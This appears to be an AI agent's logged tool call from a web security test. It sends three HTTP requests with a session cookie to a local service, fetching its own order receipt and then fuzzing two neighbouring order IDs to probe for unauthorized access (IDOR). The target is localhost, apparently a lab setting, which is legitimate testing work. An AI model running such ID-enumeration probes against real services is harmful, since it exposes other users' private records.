# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"receipt_own_300123","params":{"headers":{"Cookie":"session=eyJ1c2VyX2lkIjoxMDAzMn0.axJZJA.J8z8Ep1-G3DloL6JFGGRSnl-btQ"},"save-packet":true,"timeout":10,"url":"http://127.0.0.1:33048/order/300123/receipt"},"reason":"获取自己订单 300123 的回单作为基线","tool_name":"do_http_request"},{"identifier":"receipt_neighbor_300124","params":{"headers":{"Cookie":"session=eyJ1c2VyX2lkIjoxMDAzMn0.axJZJA.J8z8Ep1-G3DloL6JFGGRSnl-btQ"},"save-packet":true,"timeout":10,"url":"http://127.0.0.1:33048/order/300124/receipt"},"reason":"fuzz 邻近订单号 300124 验证越权","tool_name":"do_http_request"},{"identifier":"receipt_neighbor_300122","params":{"headers":{"Cookie":"session=eyJ1c2VyX2lkIjoxMDAzMn0.axJZJA.J8z8Ep1-G3DloL6JFGGRSnl-btQ"},"save-packet":true,"timeout":10,"url":"http://127.0.0.1:33048/order/300122/receipt"},"reason":"fuzz 邻近订单号 300122 验证越权","tool_name":"do_http_request"}],"identifier":"receipt_idor_probe"}
```

